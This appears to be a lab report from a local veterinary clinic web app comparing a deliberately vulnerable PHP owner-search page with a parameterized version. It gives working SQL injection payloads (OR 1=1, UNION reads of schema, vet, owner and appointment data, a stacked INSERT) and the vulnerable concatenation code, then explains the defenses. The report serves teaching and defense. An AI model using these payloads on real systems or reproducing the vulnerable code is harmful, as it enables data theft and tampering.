# SQL injection lab report · Veterinary Clinic

> Lab run on the team's **local** database only (Docker, `127.0.0.1`). The vulnerable page was never served through the public ngrok URL.

## 1. Goal

Show, with the clinic's own data, how a search page that builds SQL by concatenating user input can be abused, and how the final application prevents it.

## 2. Setup

| Item | Value |
| --- | --- |
| DBMS | PostgreSQL 17 (container `db`, project `clinica-vet`) |
| Web | PHP 8.3 + Apache (container `web`) |
| Database role used by the web | `usr_app` (least privilege, see `db/initdb/06-permisos.sql`) |
| Vulnerable page | `1buscadorduenosvulnerable.php` (owner search, local only) |
| Safe page | `buscador_seguro.php` (same search, parameterized) |
| Data | Team test data (200 owners, 400 pets, 800 appointments) |

## 3. Vulnerable vs. safe code

Both pages search owners by code and by name and show code, name, surname and phone.

**Vulnerable** (`1buscadorduenosvulnerable.php`). The typed text is pasted inside the SQL string and run with `pg_query`, which also accepts several statements separated by `;`. The database error is printed on screen:

```php
$query = "SELECT * FROM dueno WHERE 1=1";
if (!empty($codigo_dueno)) $query .= " AND codigo_dueno = '$codigo_dueno'";
if (!empty($nombre))       $query .= " AND nombre LIKE '%$nombre%'";
$res = pg_query($conexion, $query);
```

**Safe** (`buscador_seguro.php`). The SQL has placeholders (`$1`, `$2`) and the values travel separately with `pg_query_params`, which runs a single statement. The code must be digits only, `%`, `_` and `\` in the name are escaped so they are not used as wildcards, and the database error goes to the log instead of the screen:

```php
if (!ctype_digit($codigo_dueno)) { /* "El código debe ser un número." */ }
$params[] = (int) $codigo_dueno;                    $query .= " AND codigo_dueno = $" . count($params);
$params[] = '%' . addcslashes($nombre, '%_\\') . '%'; $query .= " AND nombre LIKE $" . count($params);
$res = pg_query_params($conexion, $query, $params);
```

## 4. Tests

Every input was typed in the **Nombre** field. The vulnerable query becomes `... AND nombre LIKE '%<input>%'`, so each payload starts with `%'` to close the string and ends with `--` to comment out the leftover `%'`. In the UNION payloads the six columns match the six columns of `dueno`; the page shows the 1st, 2nd, 3rd and 5th.

| # | Goal | Input | Vulnerable page | Safe page | Evidence |
| --- | --- | --- | --- | --- | --- |
| 1 | Syntax error | `'` | `Error SQL: unterminated quoted string...` printed on screen, revealing how the query is built | "No se encontró información" | [sqli-01-error.png](sqli-01-error.png) |
| 2 | Bypass the filter | `%' OR 1=1 --` | All 200 owners | "No se encontró información" | [sqli-02-or-vulnerable.png](sqli-02-or-vulnerable.png), [sqli-03-or-seguro.png](sqli-03-or-seguro.png) |
| 3 | List the tables | `%' UNION SELECT 0, table_name, table_schema, NULL, 'Tabla expuesta', NULL FROM information_schema.tables WHERE table_schema = 'public' --` | 205 rows: the 200 owners plus the 5 tables (`dueno`, `mascota`, `veterinario`, `cita`, `tratamiento`) shown as owners with code 0 | "No se encontró información" | [sqli-04-tablas.png](sqli-04-tablas.png) |
| 4 | Read `veterinario` | `%' UNION SELECT codigo_veterinario, nombre, apellidos, NULL, num_certificado, NULL FROM veterinario --` | 220 rows: owners plus the 20 veterinarians, with their licence number in the phone column | "No se encontró información" | [sqli-05-veterinarios.png](sqli-05-veterinarios.png) |
| 5 | Read hidden owner data | `%' UNION SELECT codigo_dueno, correo, direccion, NULL, telefono, NULL FROM dueno --` | 400 rows: every owner's e-mail and address, which the page never shows | "No se encontró información" | [sqli-06-correos.png](sqli-06-correos.png) |
| 6 | Read `cita` | `%' UNION SELECT codigo_cita, CAST(fecha AS TEXT), diagnostico, NULL, notas, NULL FROM cita --` | 965 rows: owners plus appointments with their date and diagnosis | "No se encontró información" | [sqli-07-citas.png](sqli-07-citas.png) |
| 7 | Stacked query (write) | `%'; INSERT INTO dueno (codigo_dueno, nombre, apellidos, correo, telefono, direccion) VALUES (999, 'Hacker', 'SQLi', 'sqli@demo.com', '5550000000', 'Inyectado') --` | The page says "No se encontró información" (it shows the result of the last statement, the `INSERT`), but owner 999 "Hacker" was created and appears in the owner list | "No se encontró información", nothing inserted | [sqli-08-insert.png](sqli-08-insert.png), [sqli-09-insert-verificado.png](sqli-09-insert-verificado.png) |

The `%'` at the start makes the first condition `nombre LIKE '%%'`, which matches every owner; that is why the UNION results come mixed with the 200 owners. `UNION` also drops duplicate rows, so the totals are slightly below the sum.

After test 7 the injected row was removed with `DELETE FROM dueno WHERE codigo_dueno = 999;`.

The row counts were reproduced on a fresh copy of the database built from `db/initdb/`, connected as `usr_app`. On the same copy, `DROP TABLE cita` as `usr_app` fails with `must be owner of table cita`.

## Screenshots

All screenshots were taken on the local lab database; names, phones, e-mails and addresses are generated test data.

**1 · A single quote breaks the query and the vulnerable page prints the PostgreSQL error**

![1 · A single quote breaks the query and the vulnerable page prints the PostgreSQL error](sqli-01-error.png)

**2 · `%' OR 1=1 --` returns all 200 owners on the vulnerable page**

![2 · `%' OR 1=1 --` returns all 200 owners on the vulnerable page](sqli-02-or-vulnerable.png)

**2 · The same input on the safe page finds nothing**

![2 · The same input on the safe page finds nothing](sqli-03-or-seguro.png)

**3 · UNION with `information_schema.tables` lists the five tables**

![3 · UNION with `information_schema.tables` lists the five tables](sqli-04-tablas.png)

**4 · UNION reads the 20 veterinarians and their licence numbers**

![4 · UNION reads the 20 veterinarians and their licence numbers](sqli-05-veterinarios.png)

**5 · UNION reads e-mails and addresses that the page never shows**

![5 · UNION reads e-mails and addresses that the page never shows](sqli-06-correos.png)

**6 · UNION reads appointment dates and diagnoses**

![6 · UNION reads appointment dates and diagnoses](sqli-07-citas.png)

**7 · A stacked `INSERT`: the page says nothing was found…**

![7 · A stacked `INSERT`: the page says nothing was found…](sqli-08-insert.png)

**7 · …but the injected owner 999 "Hacker" was created**

![7 · …but the injected owner 999 "Hacker" was created](sqli-09-insert-verificado.png)

## 5. What stopped each attack

1. **Parameterized queries.** `pg_query_params` sends the SQL and the values separately, so a quote in the input is just a character (tests 2–6), and it runs a single statement, so `;` cannot add a second one (test 7). In the final application every statement that receives user input uses `pg_query_params`; `pg_query` is only used with fixed SQL text that contains no user input (lists and drop-downs).
2. **Input validation and error handling.** The safe page only accepts digits in the code, escapes the `LIKE` wildcards, and writes database errors to the log, so test 1 reveals nothing.
3. **Least privilege.** The web connects as `usr_app`, which can read and write rows but does not own the tables, so `DROP`, `ALTER` and `CREATE` fail even if an injection gets through. It does not stop reading (tests 3–6) or inserting (test 7), which is why parameters are the main defense.
4. **Defense in depth.** CSRF token on every form, output escaped with `htmlspecialchars`, PHP errors hidden from the browser (`php.ini-production`), database port bound to `127.0.0.1`, and passwords kept in `.env`, outside the repository.

## 6. Residual risk

Test 7 shows that, through the vulnerable page, `usr_app` can write rows; the same technique would work with `UPDATE` or `DELETE`, and tests 3–6 show it can read every table the application uses. That is why the vulnerable page was removed from the public container and the lab was run only on a local database with a backup.

## 7. Conclusion

Concatenating input into SQL let us read four tables we never meant to show and insert a fake owner; passing the same input as a parameter returned nothing. The final application uses parameters everywhere it receives input, and the database role limits the damage of any mistake.
